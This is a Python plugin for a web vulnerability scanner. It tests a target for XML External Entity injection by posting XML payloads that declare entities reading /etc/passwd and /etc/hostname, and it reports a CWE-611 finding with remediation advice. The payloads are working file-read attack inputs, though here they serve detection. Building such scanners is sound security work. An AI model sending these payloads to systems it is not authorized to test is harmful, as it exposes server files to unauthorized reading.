from app.models.enums import Severity
from app.scanners.http_client import ScanHttpClient
from app.scanners.plugin_base import (
    MODE_LEVEL, BaseVulnerabilityPlugin, Finding, PluginContext, Target, register,
)

XXE_PAYLOAD = """<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>"""

XXE_PAYLOADS = [
    XXE_PAYLOAD,
    """<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>""",
]

INDICATORS = ["root:x:0:0", "daemon:x:", "bin:x:"]


@register
class XXEPlugin(BaseVulnerabilityPlugin):
    id = "xxe"
    name = "XML 外部实体检测"
    category = "injection"
    severity = Severity.HIGH
    cwe_id = "CWE-611"
    description = "检测 XML 外部实体注入（XXE）"
    active = True
    min_mode_level = MODE_LEVEL["balanced"]
    provides_indicator = True

    def run(self, target: Target, ctx: PluginContext, http: ScanHttpClient) -> list[Finding]:
        findings = []
        headers = {"Content-Type": "application/xml"}
        for payload in XXE_PAYLOADS:
            tx = http.post(target.url, headers=headers, data=payload)
            matched = next((ind for ind in INDICATORS if ind in tx.response_body), None)
            if matched:
                findings.append(self._make(tx, payload, matched))
                break
            if "xxe" in tx.response_body.lower() or "DOCTYPE" in tx.response_body:
                findings.append(self._make(tx, payload, "xxe"))
                break
        return findings

    def _make(self, tx, payload, indicator) -> Finding:
        return Finding(
            plugin_id=self.id, plugin_name=self.name, title="XML 外部实体注入 (XXE)", category=self.category,
            severity=self.severity, confidence=0.8, url=tx.url, method=tx.method,
            description="服务端解析了外部实体，存在 XXE 漏洞。",
            impact="攻击者可读取本地文件、发起 SSRF 或导致拒绝服务。",
            remediation="禁用 DTD 与外部实体解析（禁用 DOCTYPE、external entities）。",
            cwe_id=self.cwe_id, evidence=[tx.to_evidence()],
            raw_data={"payload": payload, "indicator": indicator},
        )
